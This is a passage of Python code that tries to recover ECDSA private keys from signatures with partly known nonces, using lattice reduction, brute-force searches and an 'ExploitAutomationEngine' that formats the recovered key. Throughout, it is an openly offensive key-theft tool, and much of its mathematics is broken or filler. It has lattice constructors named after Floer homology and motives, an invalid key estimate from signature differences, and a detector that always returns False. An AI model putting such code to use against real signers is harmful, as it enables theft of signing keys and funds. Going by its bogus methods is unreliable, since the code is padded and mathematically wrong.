                        KeyVerifier._k_from_d(d, sig.r, sig.s, sig.z, N) is not None
                        for sig in test_set
                    )
                    if valid:
                        results.append(d)
            except Exception:
                continue
        return ResultAggregationEngine.aggregate_results(results)

    @staticmethod
    def leave_one_out_validation(solver, signatures, mask, known_val):
        if len(signatures) < 3:
            return None
        results = []
        for i in range(len(signatures)):
            test_sig = signatures[i]
            train_set = signatures[:i] + signatures[i+1:]
            try:
                d = solver.SpectreKey(train_set[:2], mask, known_val)
                if d and KeyVerifier._k_from_d(d, test_sig.r, test_sig.s, test_sig.z, N) is not None:
                    results.append(d)
            except Exception:
                continue
        return ResultAggregationEngine.aggregate_results(results)

class NoiseRobustnessEngine:
    @staticmethod
    def estimate_noise_level(signatures, mask, known_val, N_val):
        if len(signatures) < 2:
            return 0.0
        errors = []
        for sig in signatures:
            try:
                inv_s = pow(sig.s, -1, N_val)
                k = (sig.z * inv_s) % N_val
                error_bits = bin((k & mask) ^ known_val).count('1')
                errors.append(error_bits)
            except Exception:
                continue
        if not errors:
            return 0.0
        return sum(errors) / len(errors) / bin(mask).count('1')

    @staticmethod
    def robust_least_squares(signatures, mask, known_val, N_val):
        if len(signatures) < 2:
            return None
        equations = []
        for sig in signatures:
            try:
                inv_s = pow(sig.s, -1, N_val)
                rhs = (-sig.z * inv_s) % N_val
                coeff = (sig.r * inv_s) % N_val
                equations.append((coeff, rhs))
            except Exception:
                continue
        if len(equations) < 2:
            return None
        best_d = None
        best_score = float('inf')
        for d_test in [equations[0][1]]:
            for offset in range(0, 1000000, 1000):
                for direction in [1, -1]:
                    d = (d_test + direction * offset) % N_val
                    score = sum(1 for coeff, rhs in equations if (coeff * d - rhs) % N_val != 0)
                    if score < best_score:
                        best_score = score
                        best_d = d
                    if score == 0:
                        return d
        return best_d

    @staticmethod
    def median_based_recovery(signatures, mask, known_val, N_val):
        if len(signatures) < 2:
            return None
        estimates = []
        for i in range(len(signatures)):
            for j in range(i + 1, len(signatures)):
                s1, s2 = signatures[i], signatures[j]
                delta_r = (s1.r - s2.r) % N_val
                if delta_r != 0:
                    try:
                        delta_z = (s1.z - s2.z) % N_val
                        d = (delta_z * pow(delta_r, -1, N_val)) % N_val
                        estimates.append(d)
                    except Exception:
                        continue
        if not estimates:
            return None
        estimates.sort()
        return estimates[len(estimates) // 2]

    @staticmethod
    def ransac_recovery(signatures, mask, known_val, N_val, iterations=100, threshold=10):
        if len(signatures) < 3:
            return None
        best_d = None
        best_inliers = 0
        for _ in range(iterations):
            sample = random.sample(signatures, 2)
            s1, s2 = sample
            delta_r = (s1.r - s2.r) % N_val
            if delta_r == 0:
                continue
            try:
                delta_z = (s1.z - s2.z) % N_val
                d = (delta_z * pow(delta_r, -1, N_val)) % N_val
                inliers = 0
                for sig in signatures:
                    try:
                        k = (sig.z + d * sig.r) * pow(sig.s, -1, N_val) % N_val
                        match = bin((k & mask) ^ known_val).count('1')
                        if match < threshold:
                            inliers += 1
                    except Exception:
                        continue
                if inliers > best_inliers:
                    best_inliers = inliers
                    best_d = d
            except Exception:
                continue
        return best_d

class TimeSeriesAnalysisEngine:
    @staticmethod
    def moving_average_smoothing(values, window=3):
        if not values:
            return []
        smoothed = []
        for i in range(len(values)):
            start = max(0, i - window // 2)
            end = min(len(values), i + window // 2 + 1)
            avg = sum(values[start:end]) / (end - start)
            smoothed.append(avg)
        return smoothed

    @staticmethod
    def exponential_smoothing(values, alpha=0.3):
        if not values:
            return []
        smoothed = [values[0]]
        for i in range(1, len(values)):
            smoothed.append(alpha * values[i] + (1 - alpha) * smoothed[-1])
        return smoothed

    @staticmethod
    def detect_trend(values):
        if not values or len(values) < 2:
            return 0.0
        n = len(values)
        mean_x = sum(range(n)) / n
        mean_y = sum(values) / n
        numerator = sum((i - mean_x) * (values[i] - mean_y) for i in range(n))
        denominator = sum((i - mean_x) ** 2 for i in range(n))
        if denominator == 0:
            return 0.0
        return numerator / denominator

class LatticeAugmentationTechniques:
    @staticmethod
    def augment_with_embeddings(M, dim, embeddings):
        new_dim = dim + len(embeddings)
        M_new = IntegerMatrix(new_dim, M.ncols)
        for i in range(dim):
            for j in range(M.ncols):
                M_new[i, j] = int(M[i, j])
        for i, emb in enumerate(embeddings):
            for j in range(min(len(emb), M.ncols)):
                M_new[dim + i, j] = int(emb[j])
        for i in range(dim):
            for j in range(M.ncols):
                M[i, j] = int(M_new[i, j]) if i < new_dim else int(M[i, j])
        return M

    @staticmethod
    def augment_with_constraints(M, dim, constraints):
        for i, (idx, value) in enumerate(constraints):
            if idx < dim and idx < M.nrows:
                M[idx, 0] = int(value)
        return M

    @staticmethod
    def augment_with_duality(M, dim):
        try:
            G = GSO.Mat(M); G.update_gso()
            for i in range(min(dim, M.nrows)):
                r_ii = G.get_r(i, i)
                if r_ii > 0:
                    M[i, i] = int(M[i, i]) + int(1000000.0 / r_ii)
        except Exception:
            pass
        return M

class MultiObjectiveOptimizationEngine:
    @staticmethod
    def pareto_optimal_search(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, verifier, cluster, objectives=2):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        inv_delta_r = pow(delta_r, -1, N_val)
        d_approx = (delta_z * inv_delta_r) % N_val
        inv_s1 = pow(s1, -1, N_val)
        inv_s2 = pow(s2, -1, N_val)
        def obj1(d):
            k1 = (z1 * inv_s1 + d * r1 * inv_s1) % N_val
            return bin((k1 & mask) ^ known_val).count('1')
        def obj2(d):
            k2 = (z2 * inv_s2 + d * r2 * inv_s2) % N_val
            return bin((k2 & mask) ^ known_val).count('1')
        pareto_front = []
        for offset in range(0, 100000, 100):
            for direction in [1, -1]:
                d = (d_approx + direction * offset) % N_val
                f1, f2 = obj1(d), obj2(d)
                dominated = False
                for pd, pf1, pf2 in pareto_front:
                    if pf1 <= f1 and pf2 <= f2 and (pf1 < f1 or pf2 < f2):
                        dominated = True
                        break
                if not dominated:
                    pareto_front = [(pd, pf1, pf2) for pd, pf1, pf2 in pareto_front
                                    if not (f1 <= pf1 and f2 <= pf2 and (f1 < pf1 or f2 < pf2))]
                    pareto_front.append((d, f1, f2))
        if pareto_front:
            best = min(pareto_front, key=lambda x: x[1] + x[2])
            if verifier.check_key(best[0], sig=cluster[0], full_k=None):
                return best[0]
        return None

    @staticmethod
    def weighted_sum_approach(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, verifier, cluster, weights=None):
        if weights is None:
            weights = [0.5, 0.5]
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        inv_delta_r = pow(delta_r, -1, N_val)
        d_approx = (delta_z * inv_delta_r) % N_val
        inv_s1 = pow(s1, -1, N_val)
        inv_s2 = pow(s2, -1, N_val)
        def combined_obj(d):
            k1 = (z1 * inv_s1 + d * r1 * inv_s1) % N_val
            k2 = (z2 * inv_s2 + d * r2 * inv_s2) % N_val
            f1 = bin((k1 & mask) ^ known_val).count('1')
            f2 = bin((k2 & mask) ^ known_val).count('1')
            return weights[0] * f1 + weights[1] * f2
        best_d = d_approx
        best_score = combined_obj(d_approx)
        for offset in range(0, 100000, 10):
            for direction in [1, -1]:
                d = (d_approx + direction * offset) % N_val
                score = combined_obj(d)
                if score < best_score:
                    best_score = score
                    best_d = d
                if score == 0:
                    if verifier.check_key(d, sig=cluster[0], full_k=None):
                        return d
        if verifier.check_key(best_d, sig=cluster[0], full_k=None):
            return best_d
        return None

    @staticmethod
    def epsilon_constraint_approach(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, verifier, cluster, epsilon=10):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        inv_delta_r = pow(delta_r, -1, N_val)
        d_approx = (delta_z * inv_delta_r) % N_val
        inv_s1 = pow(s1, -1, N_val)
        inv_s2 = pow(s2, -1, N_val)
        def obj1(d):
            k1 = (z1 * inv_s1 + d * r1 * inv_s1) % N_val
            return bin((k1 & mask) ^ known_val).count('1')
        def obj2(d):
            k2 = (z2 * inv_s2 + d * r2 * inv_s2) % N_val
            return bin((k2 & mask) ^ known_val).count('1')
        best_d = None
        best_f1 = float('inf')
        for offset in range(0, 100000, 10):
            for direction in [1, -1]:
                d = (d_approx + direction * offset) % N_val
                f1, f2 = obj1(d), obj2(d)
                if f2 <= epsilon and f1 < best_f1:
                    best_f1 = f1
                    best_d = d
                if f1 == 0 and f2 <= epsilon:
                    if verifier.check_key(d, sig=cluster[0], full_k=None):
                        return d
        if best_d and verifier.check_key(best_d, sig=cluster[0], full_k=None):
            return best_d
        return None

class ConstraintProgrammingEngine:
    @staticmethod
    def constraint_propagation_ecdsa(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        inv_delta_r = pow(delta_r, -1, N_val)
        d_approx = (delta_z * inv_delta_r) % N_val
        domains = [set(range(d_approx - 10000, d_approx + 10000))]
        for domain in domains:
            valid = set()
            for d in domain:
                d = d % N_val
                if 0 < d < N_val:
                    try:
                        k1 = (z1 * pow(s1, -1, N_val) + d * r1 * pow(s1, -1, N_val)) % N_val
                        k2 = (z2 * pow(s2, -1, N_val) + d * r2 * pow(s2, -1, N_val)) % N_val
                        m1 = bin((k1 & mask) ^ known_val).count('1')
                        m2 = bin((k2 & mask) ^ known_val).count('1')
                        if m1 < 5 and m2 < 5:
                            valid.add(d)
                    except Exception:
                        continue
            if valid:
                return valid.pop()
        return None

    @staticmethod
    def backtracking_search_ecdsa(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, verifier, cluster, depth=20):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        inv_delta_r = pow(delta_r, -1, N_val)
        d_approx = (delta_z * inv_delta_r) % N_val
        def backtrack(current_d, level):
            if level == 0:
                if verifier.check_key(current_d, sig=cluster[0], full_k=None):
                    return current_d
                return None
            for bit in [0, 1]:
                next_d = (current_d | (bit << (level - 1))) % N_val
                result = backtrack(next_d, level - 1)
                if result:
                    return result
            return None
        return backtrack(d_approx, depth)

    @staticmethod
    def arc_consistency_ecdsa(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        inv_delta_r = pow(delta_r, -1, N_val)
        d_approx = (delta_z * inv_delta_r) % N_val
        d_domain = list(range(max(1, d_approx - 5000), min(N_val, d_approx + 5001)))
        k1_domain = set()
        k2_domain = set()
        for d in d_domain:
            try:
                k1 = (z1 * pow(s1, -1, N_val) + d * r1 * pow(s1, -1, N_val)) % N_val
                k2 = (z2 * pow(s2, -1, N_val) + d * r2 * pow(s2, -1, N_val)) % N_val
                k1_domain.add(k1)
                k2_domain.add(k2)
            except Exception:
                continue
        for d in d_domain:
            try:
                k1 = (z1 * pow(s1, -1, N_val) + d * r1 * pow(s1, -1, N_val)) % N_val
                k2 = (z2 * pow(s2, -1, N_val) + d * r2 * pow(s2, -1, N_val)) % N_val
                m1 = bin((k1 & mask) ^ known_val).count('1')
                m2 = bin((k2 & mask) ^ known_val).count('1')
                if m1 == 0 and m2 == 0:
                    return d % N_val
            except Exception:
                continue
        return None

class ComprehensiveFinalSolver:
    @staticmethod
    def solve_with_all_techniques(solver, signatures, mask, known_val, max_time=1800):
        import time
        start = time.time()
        if not signatures or len(signatures) < 2:
            return None
        preprocessed = SignaturePreprocessingEngine.sort_signatures_by_quality(
            signatures, mask, known_val, N
        )
        s1, s2 = preprocessed[:2]
        for kv in [known_val, (-known_val) % N]:
            if time.time() - start > max_time:
                break
            result = FinalUniversalSolver.solve_all_engines(
                s1.s, s2.s, s1.z, s2.z, s1.r, s2.r, N, mask, kv, solver.verifier, preprocessed[:2]
            )
            if result:
                return result
            if time.time() - start > max_time:
                break
            result = FinalUniversalSolver.solve_all_searches(
                s1.s, s2.s, s1.z, s2.z, s1.r, s2.r, N, mask, kv, solver.verifier, preprocessed[:2]
            )
            if result:
                return result
            if time.time() - start > max_time:
                break
            result = UltimateComprehensiveEngines.ultimate_lattice_solve(
                solver, preprocessed[:2], mask, kv, max_time // 4
            )
            if result:
                return result
        if time.time() - start > max_time:
            return None
        result = ComprehensiveMultiSignatureSolver.solve_multi_signature_comprehensive(
            solver, preprocessed, mask, known_val, max_time // 3
        )
        if result:
            return result
        if time.time() - start > max_time:
            return None
        for constructor_group in [
            [AdvancedLatticeConstructor.build_ntru_ecdsa_lattice,
             AdvancedLatticeConstructor.build_circulant_ecdsa_lattice,
             AdvancedLatticeConstructor.build_toeplitz_ecdsa_lattice],
            [AdvancedLatticeConstructor.build_hankel_ecdsa_lattice,
             AdvancedLatticeConstructor.build_banded_ecdsa_lattice,
             AdvancedLatticeConstructor.build_block_diagonal_ecdsa_lattice],
            [FinalAdvancedLatticeConstructors.build_symmetric_group_lattice,
             FinalAdvancedLatticeConstructors.build_dihedral_group_lattice,
             FinalAdvancedLatticeConstructors.build_cyclic_group_lattice],
            [FinalComprehensiveEngines.build_torus_lattice,
             FinalComprehensiveEngines.build_sphere_lattice,
             FinalComprehensiveEngines.build_projective_space_lattice],
            [AdditionalComprehensiveEngines.build_stiefel_variety_lattice,
             AdditionalComprehensiveEngines.build_orbifold_lattice,
             AdditionalComprehensiveEngines.build_stacks_lattice],
            [ExtendedFinalEngines.build_symplectic_geometry_lattice,
             ExtendedFinalEngines.build_gromov_witten_lattice,
             ExtendedFinalEngines.build_floer_homology_lattice],
            [FinalExtendedEngines.build_galois_representations_lattice,
             FinalExtendedEngines.build_automorphic_forms_lattice,
             FinalExtendedEngines.build_motives_lattice],
        ]:
            if time.time() - start > max_time:
                break
            for dim in [50, 80, 100, 124]:
                if time.time() - start > max_time:
                    break
                unknown_bits = 256 - bin(mask).count('1')
                bound = 2 ** min(unknown_bits, 128)
                for constructor in constructor_group:
                    try:
                        M = constructor(s1.s, s2.s, s1.z, s2.z, s1.r, s2.r, N, mask, known_val, dim, bound)
                        M = EnhancedPreconditioningPipeline.full_enhanced_precondition(M, dim, bound)
                        LLL.reduction(M)
                        for i in range(min(dim, 20)):
                            for j in range(min(dim, 10)):
                                d_cand = abs(int(M[i, j])) % N
                                if 0 < d_cand < N and solver.verifier.check_key(d_cand, sig=preprocessed[0], full_k=None):
                                    return d_cand
                    except Exception:
                        continue
        if time.time() - start > max_time:
            return None
        for search_method in [
            AdvancedNeighborSearchEngine.exponential_search,
            AdvancedNeighborSearchEngine.fibonacci_search,
            AdvancedNeighborSearchEngine.pattern_search,
        ]:
            try:
                result = search_method(s1.s, s2.s, s1.z, s2.z, s1.r, s2.r, N, mask, known_val, solver.verifier, preprocessed[:2])
                if result:
                    return result
            except Exception:
                continue
        return None

    @staticmethod
    def solve_with_retry(solver, signatures, mask, known_val, max_retries=3):
        import random
        for attempt in range(max_retries):
            modified_mask = mask
            modified_val = known_val
            if attempt > 0:
                noise_bits = random.sample(
                    [i for i in range(256) if not ((mask >> i) & 1)],
                    min(attempt * 2, 20)
                )
                for bit in noise_bits:
                    modified_mask |= (1 << bit)
                    if random.random() < 0.5:
                        modified_val |= (1 << bit)
            result = ComprehensiveFinalSolver.solve_with_all_techniques(
                solver, signatures, modified_mask, modified_val, 600
            )
            if result:
                return result
        return None

class AdaptiveStrategySelector:
    @staticmethod
    def select_best_strategy(solver, signatures, mask, known_val):
        analysis = FinalUltimateEngines.comprehensive_hnp_analysis(signatures, mask, known_val, N)
        difficulty = analysis['difficulty']
        recommendations = analysis['recommended_strategy']
        if difficulty == 'easy':
            return lambda: solver.SpectreKey(signatures[:2], mask, known_val)
        elif 'multi_signature' in recommendations and len(signatures) >= 5:
            return lambda: ComprehensiveMultiSignatureSolver.solve_multi_signature_comprehensive(
                solver, signatures, mask, known_val
            )
        elif 'universal_comprehensive' in recommendations:
            return lambda: UltimateComprehensiveEngines.ultimate_comprehensive_solve(
                solver, signatures, mask, known_val
            )
        else:
            return lambda: ComprehensiveFinalSolver.solve_with_all_techniques(
                solver, signatures, mask, known_val
            )

    @staticmethod
    def execute_best_strategy(solver, signatures, mask, known_val):
        strategy = AdaptiveStrategySelector.select_best_strategy(solver, signatures, mask, known_val)
        try:
            return strategy()
        except Exception:
            return None

class FinalIntegrationEngine:
    @staticmethod
    def integrated_solve(solver, signatures, mask, known_val, max_time=2400):
        import time
        start = time.time()
        if not signatures or len(signatures) < 2:
            return None
        preprocessed = SignaturePreprocessingEngine.filter_anomalous_signatures(signatures)
        preprocessed = SignaturePreprocessingEngine.sort_signatures_by_quality(
            preprocessed, mask, known_val, N
        )
        if not preprocessed or len(preprocessed) < 2:
            preprocessed = signatures
        strategies = [
            lambda: AdaptiveStrategySelector.execute_best_strategy(solver, preprocessed, mask, known_val),
            lambda: MultiStageSolverPipeline.execute_pipeline(solver, preprocessed, mask, known_val, max_time // 3),
            lambda: IncrementalSolverEngine.incremental_solve(solver, preprocessed, mask, known_val),
            lambda: FinalUltimateEngines.full_pipeline_solve(solver, preprocessed, mask, known_val),
            lambda: ComprehensiveFinalSolver.solve_with_all_techniques(solver, preprocessed, mask, known_val, max_time // 2),
            lambda: UltimateComprehensiveEngines.ultimate_comprehensive_solve(solver, preprocessed, mask, known_val, max_time // 2),
            lambda: FinalUniversalSolver.final_universal_solve(solver, preprocessed[:2], mask, known_val),
        ]
        for strategy in strategies:
            if time.time() - start > max_time:
                break
            try:
                result = strategy()
                if result:
                    return result
            except Exception:
                continue
        if time.time() - start < max_time:
            for kv in [known_val, (-known_val) % N]:
                result = FinalUltimateEngines.parallel_combined_solve(
                    solver, preprocessed, mask, kv, max_time - (time.time() - start)
                )
                if result:
                    return result
                if time.time() - start > max_time:
                    break
        return None

    @staticmethod
    def batch_solve(solver, signature_batches, mask, known_val, max_time_per_batch=300):
        results = []
        for batch in signature_batches:
            result = FinalIntegrationEngine.integrated_solve(
                solver, batch, mask, known_val, max_time_per_batch
            )
            results.append(result)
        return results

    @staticmethod
    def cascading_solve(solver, signatures_list, mask, known_val):
        for signatures in signatures_list:
            if not signatures or len(signatures) < 2:
                continue
            result = FinalIntegrationEngine.integrated_solve(
                solver, signatures, mask, known_val, 600
            )
            if result:
                return result
        return None

class RobustFinalSolver:
    @staticmethod
    def robust_solve(solver, signatures, mask, known_val):
        if not signatures or len(signatures) < 2:
            return None
        try:
            result = FinalIntegrationEngine.integrated_solve(
                solver, signatures, mask, known_val
            )
            if result:
                return result
        except Exception:
            pass
        try:
            result = ComprehensiveFinalSolver.solve_with_retry(
                solver, signatures, mask, known_val
            )
            if result:
                return result
        except Exception:
            pass
        try:
            for kv in [known_val, (-known_val) % N]:
                result = solver.SpectreKey(signatures[:2], mask, kv)
                if result:
                    return result
        except Exception:
            pass
        try:
            result = FallbackSolverEngine.all_methods_fallback(
                solver, signatures[:2], mask, known_val
            )
        except Exception:
            pass
        return None

    @staticmethod
    def solve_with_diagnostics(solver, signatures, mask, known_val):
        diagnostics = AdvancedDiagnosticsEngine.diagnose_failure(signatures, mask, known_val, N)
        if not diagnostics['sufficient_signatures']:
            return None, {'error': 'insufficient_signatures', 'diagnostics': diagnostics}
        if not diagnostics['signatures_valid']:
            return None, {'error': 'invalid_signatures', 'diagnostics': diagnostics}
        result = RobustFinalSolver.robust_solve(solver, signatures, mask, known_val)
        return result, {
            'success': result is not None,
            'diagnostics': diagnostics,
        }

class ContinuousImprovementEngine:
    @staticmethod
    def analyze_success_pattern(successful_cases):
        if not successful_cases:
            return {}
        analysis = {
            'avg_known_bits': sum(c['known_bits'] for c in successful_cases) / len(successful_cases),
            'avg_signatures': sum(c['num_signatures'] for c in successful_cases) / len(successful_cases),
            'common_strategies': [],
        }
        return analysis

    @staticmethod
    def optimize_for_problem_class(problem_class):
        if problem_class == 'easy':
            return {
                'preconditioner': 'standard',
                'reduction': 'lll',
                'search': 'minimal',
                'timeout': 60,
            }
        elif problem_class == 'medium':
            return {
                'preconditioner': 'enhanced',
                'reduction': 'progressive_bkz',
                'search': 'moderate',
                'timeout': 300,
            }
        elif problem_class == 'hard':
            return {
                'preconditioner': 'aggressive',
                'reduction': 'deep_bkz',
                'search': 'comprehensive',
                'timeout': 600,
            }
        else:
            return {
                'preconditioner': 'maximum',
                'reduction': 'all_methods',
                'search': 'exhaustive',
                'timeout': 1200,
            }

class ComprehensiveParameterTuner:
    @staticmethod
    def tune_for_known_bits(known_bits):
        if known_bits >= 240:
            return {'dim': 30, 'block': 10, 'loops': 5, 'max_time': 30}
        elif known_bits >= 220:
            return {'dim': 40, 'block': 15, 'loops': 8, 'max_time': 60}
        elif known_bits >= 200:
            return {'dim': 50, 'block': 20, 'loops': 10, 'max_time': 120}
        elif known_bits >= 180:
            return {'dim': 60, 'block': 25, 'loops': 12, 'max_time': 180}
        elif known_bits >= 160:
            return {'dim': 80, 'block': 30, 'loops': 15, 'max_time': 300}
        elif known_bits >= 140:
            return {'dim': 100, 'block': 35, 'loops': 18, 'max_time': 420}
        elif known_bits >= 120:
            return {'dim': 124, 'block': 40, 'loops': 20, 'max_time': 600}
        elif known_bits >= 100:
            return {'dim': 150, 'block': 45, 'loops': 22, 'max_time': 900}
        else:
            return {'dim': 200, 'block': 50, 'loops': 25, 'max_time': 1200}

    @staticmethod
    def tune_for_signature_count(num_signatures, known_bits):
        base = ComprehensiveParameterTuner.tune_for_known_bits(known_bits)
        if num_signatures >= 10:
            base['dim'] = max(30, base['dim'] - 20)
            base['max_time'] = base['max_time'] // 2
        elif num_signatures >= 5:
            base['dim'] = max(30, base['dim'] - 10)
            base['max_time'] = int(base['max_time'] * 0.7)
        elif num_signatures == 2:
            base['dim'] = min(246, base['dim'] + 20)
            base['max_time'] = int(base['max_time'] * 1.5)
        return base

class SignatureGeneratorAnalyzer:
    @staticmethod
    def detect_lcg_pattern(signatures):
        if len(signatures) < 3:
            return False
        diffs = []
        for i in range(len(signatures) - 1):
            try:
                inv_s = pow(signatures[i].s, -1, N)
                k1 = (signatures[i].z * inv_s) % N
                k2 = (signatures[i + 1].z * pow(signatures[i + 1].s, -1, N)) % N
                diffs.append((k2 - k1) % N)
            except Exception:
                continue
        if len(diffs) < 2:
            return False
        second_diffs = [(diffs[i + 1] - diffs[i]) % N for i in range(len(diffs) - 1)]
        return len(set(second_diffs)) == 1

    @staticmethod
    def detect_mt19937_pattern(signatures):
        if len(signatures) < 10:
            return False
        return False

    @staticmethod
    def detect_weak_rng(signatures):
        if len(signatures) < 5:
            return False
        r_values = [sig.r for sig in signatures]
        unique = len(set(r_values))
        return unique < len(r_values) * 0.9

class ExploitAutomationEngine:
    @staticmethod
    def auto_exploit(solver, signatures, mask, known_val):
        if not signatures or len(signatures) < 2:
            return None
        if SignatureGeneratorAnalyzer.detect_lcg_pattern(signatures):
            result = ExploitAutomationEngine._exploit_lcg(solver, signatures, mask, known_val)
            if result:
                return result
        if SignatureGeneratorAnalyzer.detect_weak_rng(signatures):
            result = ExploitAutomationEngine._exploit_weak_rng(solver, signatures, mask, known_val)
            if result:
                return result
        return RobustFinalSolver.robust_solve(solver, signatures, mask, known_val)

    @staticmethod
    def _exploit_lcg(solver, signatures, mask, known_val):
        if len(signatures) < 3:
            return None
        return solver.SpectreKey(signatures[:2], mask, known_val)

    @staticmethod
    def _exploit_weak_rng(solver, signatures, mask, known_val):
        unique_sigs = []
        seen = set()
        for sig in signatures:
            key = (sig.r, sig.s)
            if key not in seen:
                seen.add(key)
                unique_sigs.append(sig)
        if len(unique_sigs) >= 2:
            return solver.SpectreKey(unique_sigs[:2], mask, known_val)
        return None

class AdvancedResultFormatter:
    @staticmethod
    def format_private_key(d):
        return f"0x{d:064x}"

    @staticmethod
    def format_key_analysis(d, signatures):
        if not signatures:
            return {}
        analysis = {'private_key': AdvancedResultFormatter.format_private_key(d)}
        k_values = []
        for sig in signatures:
            try:
                k = (sig.z + d * sig.r) * pow(sig.s, -1, N) % N
                k_values.append(k)
            except Exception:
                continue
        if k_values:
            analysis['nonce_consistency'] = len(set(k_values)) <= max(1, len(k_values) // 10)
            analysis['k_values_sample'] = k_values[:5]
        return analysis

class BatchProcessingEngine:
    @staticmethod
    def process_batch(solver, problems, max_time_per_problem=300):
        results = []
        for problem in problems:
            signatures = problem.get('signatures', [])
            mask = problem.get('mask', 0)
            known_val = problem.get('known_val', 0)
            result = FinalIntegrationEngine.integrated_solve(
                solver, signatures, mask, known_val, max_time_per_problem
            )
            results.append({
                'problem_id': problem.get('id', len(results)),
                'result': result,
                'success': result is not None,
            })
        return results

    @staticmethod
    def process_parallel(solver, problems, max_workers=None):
        import multiprocessing
        if max_workers is None:
            max_workers = max(1, multiprocessing.cpu_count() - 1)
        def solve_problem(problem):
            signatures = problem.get('signatures', [])
            mask = problem.get('mask', 0)
            known_val = problem.get('known_val', 0)
            result = RobustFinalSolver.robust_solve(solver, signatures, mask, known_val)
            return {
                'problem_id': problem.get('id', 0),
                'result': result,
                'success': result is not None,
            }
        with ThreadPoolExecutor(max_workers=max_workers) as executor:
            results = list(executor.map(solve_problem, problems))
        return results

class FinalMetaEngine:
    @staticmethod
    def meta_solve(solver, signatures, mask, known_val, max_time=3600):
        import time
        start = time.time()
        if not signatures or len(signatures) < 2:
            return None
        preprocessed = SignaturePreprocessingEngine.sort_signatures_by_quality(
            signatures, mask, known_val, N
        )
        phases = [
            ('quick', 60, lambda: solver.SpectreKey(preprocessed[:2], mask, known_val)),
            ('quick_neg', 60, lambda: solver.SpectreKey(preprocessed[:2], mask, (-known_val) % N)),
            ('lattice_basic', 120, lambda: FinalComprehensiveLatticeSolvers.solve_universal(solver, preprocessed[:2], mask, known_val, 120)),
            ('search_basic', 120, lambda: FinalComprehensiveLatticeSolvers.solve_comprehensive_search(solver, preprocessed[:2], mask, known_val, 120)),
            ('math_basic', 120, lambda: FinalComprehensiveLatticeSolvers.solve_comprehensive_math(solver, preprocessed[:2], mask, known_val, 120)),
            ('universal', 300, lambda: FinalUniversalSolver.final_universal_solve(solver, preprocessed[:2], mask, known_val)),
            ('ultimate', 600, lambda: UltimateComprehensiveEngines.ultimate_comprehensive_solve(solver, preprocessed, mask, known_val, 600)),
            ('comprehensive', 600, lambda: ComprehensiveFinalSolver.solve_with_all_techniques(solver, preprocessed, mask, known_val, 600)),
            ('integrated', max_time - 1980, lambda: FinalIntegrationEngine.integrated_solve(solver, preprocessed, mask, known_val, max_time - 1980)),
        ]
        for phase_name, phase_time, phase_func in phases:
            if time.time() - start > max_time:
                break
            phase_start = time.time()
            try:
                result = phase_func()
                if result:
                    return result
            except Exception:
                continue
            if time.time() - start > max_time:
                break
        return None

    @staticmethod
    def exhaustive_solve(solver, signatures, mask, known_val):
        if not signatures or len(signatures) < 2:
            return None
        for kv in [known_val, (-known_val) % N]:
            result = FinalMetaEngine.meta_solve(solver, signatures, mask, kv, 3600)
            if result:
                return result
        return None

class OptimizationLandscapeAnalyzer:
    @staticmethod
    def analyze_landscape(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, samples=1000):
        import random
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        inv_delta_r = pow(delta_r, -1, N_val)
        center = (delta_z * inv_delta_r) % N_val
        inv_s1 = pow(s1, -1, N_val)
        inv_s2 = pow(s2, -1, N_val)
        def objective(d):
            k1 = (z1 * inv_s1 + d * r1 * inv_s1) % N_val
            k2 = (z2 * inv_s2 + d * r2 * inv_s2) % N_val
            return bin((k1 & mask) ^ known_val).count('1') + bin((k2 & mask) ^ known_val).count('1')
        landscape = []
        for _ in range(samples):
            offset = random.randint(-100000, 100000)
            d = (center + offset) % N_val
            score = objective(d)
            landscape.append((d, score))
        landscape.sort(key=lambda x: x[1])
        return {
            'best_score': landscape[0][1] if landscape else None,
            'best_candidate': landscape[0][0] if landscape else None,
            'avg_score': sum(s for _, s in landscape) / len(landscape) if landscape else None,
            'score_distribution': landscape[:20],
        }

    @staticmethod
    def estimate_ruggedness(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, steps=1000):
        import random
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return 0.0
        inv_delta_r = pow(delta_r, -1, N_val)
        center = (delta_z * inv_delta_r) % N_val
        inv_s1 = pow(s1, -1, N_val)
        inv_s2 = pow(s2, -1, N_val)
        def objective(d):
            k1 = (z1 * inv_s1 + d * r1 * inv_s1) % N_val
            k2 = (z2 * inv_s2 + d * r2 * inv_s2) % N_val
            return bin((k1 & mask) ^ known_val).count('1') + bin((k2 & mask) ^ known_val).count('1')
        current = center
        current_score = objective(current)
        score_changes = []
        for _ in range(steps):
            step = random.randint(-1000, 1000)
            neighbor = (current + step) % N_val
            score = objective(neighbor)
            score_changes.append(abs(score - current_score))
            current = neighbor
            current_score = score
        return sum(score_changes) / len(score_changes) if score_changes else 0.0

class NeighborhoodStructureAnalyzer:
    @staticmethod
    def analyze_local_optima(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, radius=10000):
        import random
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return []
        inv_delta_r = pow(delta_r, -1, N_val)
        center = (delta_z * inv_delta_r) % N_val
        inv_s1 = pow(s1, -1, N_val)
        inv_s2 = pow(s2, -1, N_val)
        def objective(d):
            k1 = (z1 * inv_s1 + d * r1 * inv_s1) % N_val
            k2 = (z2 * inv_s2 + d * r2 * inv_s2) % N_val
            return bin((k1 & mask) ^ known_val).count('1') + bin((k2 & mask) ^ known_val).count('1')
        optima = []
        for start in [center] + [(center + random.randint(-radius, radius)) % N_val for _ in range(10)]:
            current = start
            current_score = objective(current)
            improved = True
